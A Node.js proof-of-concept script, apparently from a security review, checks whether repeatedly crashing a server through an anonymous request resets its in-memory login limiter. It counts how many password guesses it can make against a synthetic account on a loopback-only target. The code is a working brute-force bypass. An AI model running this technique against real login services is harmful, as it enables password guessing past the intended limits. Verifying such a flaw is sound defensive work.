// Does an anonymous crash reset the in-memory login limiter? Synthetic account only.
import { spawnSync } from 'node:child_process';
import { PASSWORD } from '../../../../../scripts/lib/client.mjs';
const base = process.argv[2];
if (!base.startsWith('http://127.0.0.1:')) throw new Error('loopback only');
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const post = async (path, body) => (await fetch(base + '/api/v1' + path, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(body) })).status;
const up = async () => { for (let i = 0; i < 240; i++) { try { if ((await fetch(base + '/api/v1/maintenance', { signal: AbortSignal.timeout(1000) })).status === 200) return; } catch {} await sleep(250); } throw new Error('not back'); };
const email = 'vitima-sintetica@exemplo.local';
const reg = await post('/auth/register', { email, password: PASSWORD, displayName: 'Vitima Sintetica' });
console.log('register synthetic account:', reg);
// Guesses until the limiter answers 429; returns how many passwords were actually evaluated.
const burn = async () => { let evaluated = 0, last; for (let i = 0; i < 20; i++) { last = await post('/auth/login', { email, password: 'errada-' + Math.random() }); if (last === 429) break; evaluated++; } return { evaluated, last }; };
const started = Date.now(); let total = 0;
for (let cycle = 0; cycle <= 5; cycle++) {
  const r = await burn(); total += r.evaluated;
  const correct = await post('/auth/login', { email, password: PASSWORD });
  console.log(`cycle ${cycle}: evaluated=${r.evaluated} then=${r.last}; correct password while blocked => ${correct}`);
  if (cycle === 5) break;
  await sleep(10500); // let Docker's restart back-off reset, as a patient attacker would
  const out = spawnSync('node', [new URL('./repro.mjs', import.meta.url).pathname, base], { encoding: 'utf8' }).stdout.trim().split('\n').pop();
  console.log('   anonymous crash request ->', out); await sleep(1500); await up();
}
console.log(`TOTAL passwords evaluated for ONE account from ONE address: ${total} in ${((Date.now() - started) / 1000).toFixed(0)}s (documented limit: 8 per 10 minutes)`);
// Positive end: after one more reset, the right guess succeeds.
await sleep(10500); spawnSync('node', [new URL('./repro.mjs', import.meta.url).pathname, base]); await sleep(1500); await up();
console.log('right password right after a forced reset =>', await post('/auth/login', { email, password: PASSWORD }));
